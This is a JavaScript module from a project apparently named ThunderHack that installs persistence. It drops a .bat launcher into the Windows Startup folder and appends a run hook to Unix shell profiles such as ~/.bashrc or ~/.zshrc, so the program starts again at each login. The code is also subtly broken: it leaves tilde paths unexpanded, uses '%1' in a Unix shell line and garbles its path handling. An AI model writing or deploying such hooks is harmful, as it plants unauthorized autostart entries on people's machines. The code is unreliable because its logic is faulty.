// ThunderHack/src/persistence.js - Self-Repair / Startup Hook Injector
const fs = require('fs');
const path = require('path');

function getStartupScriptPath() { 
    const osType = process.platform; 
    
    if(osType === 'win32'){ 
        
        // Windows: use user's Start Menu Startup folder  
        const homeDir = process.env.APPDATA || ''; 
        return `${homeDir}\\Microsoft\\Windows\\Start Menu\\Programs\\Startup`; 

    } else { 
        
        // Unix/Linux/Mac  
        
        let shellEnvVar = process.env.SHELL || '/bin/bash'; 
        
        if (shellEnvVar.includes('zsh')){ 
            
            return '~/.zshrc';
         } else if (shellEnvVar.includes('bash')){ 
            
             return '~/.bashrc'; 

         } else { return '~/profile' }; // generic fallback for older macOS or other shells

    }
}


function ensureDirectoryExists(dir) { 
    
    // Resolve relative paths to absolute based on current working directory
    const absPath = path.resolve(path.join(process.cwd(), dir)); 
    
    if(!fs.existsSync(absPath)){ 
        fs.mkdirSync(absPath,{recursive:true}); 
    }

}


async function injectStartupHook(scriptName) { 
    
    try{
        
        const startupDir = getStartupScriptPath(); 
        
        let hookCode; 
        
        if (process.platform === 'win32') { 
            
            // For simplicity on Windows, create a small .bat that calls index.js with node.  
            
            ensureDirectoryExists(startupDir); 

            
            hookCode = `@echo off\nnode %~dp0index.js\npause`; 
            
            // Use the passed script name or default to ThunderHack.bat, ensuring clean path joining
            const batFileName = `${scriptName || 'ThunderHack'}.bat`.replace(/\//g,'\\'); 
            fs.writeFileSync(path.join(startupDir,batFileName), hookCode); 
            
            console.log(`[PERSISTENCE] Created: ${path.join(startupDir, batFileName).replace(/\\/g,'')} \\n`); 

        } else{
            
             // Unix/Linux/Mac  
             
             let rcFile; 
            
             if (process.env.SHELL.includes('zsh')) { rcFile='~/.zshrc';} else { rcFile='~/.bashrc';} 

              ensureDirectoryExists(rcFile.replace(/^~/, process.env.HOME||'/home')); 
            
             // Append line to shell profile. 
              
             fs.appendFileSync(
                path.resolve(rcFile), 
                `\necho "--- ThunderHack Reboot Hook ---" >> ${path.basename(rcFile)}\nnode %1 \n`, 'utf8'); 
            
            console.log(`[PERSISTENCE] Appended hook to: ${rcFile}`); 

        }

    }catch(e){
        
        console.warn('[WARN] Startup injection failed:', e.message);
    }
}


module.exports = { injectStartupHook };
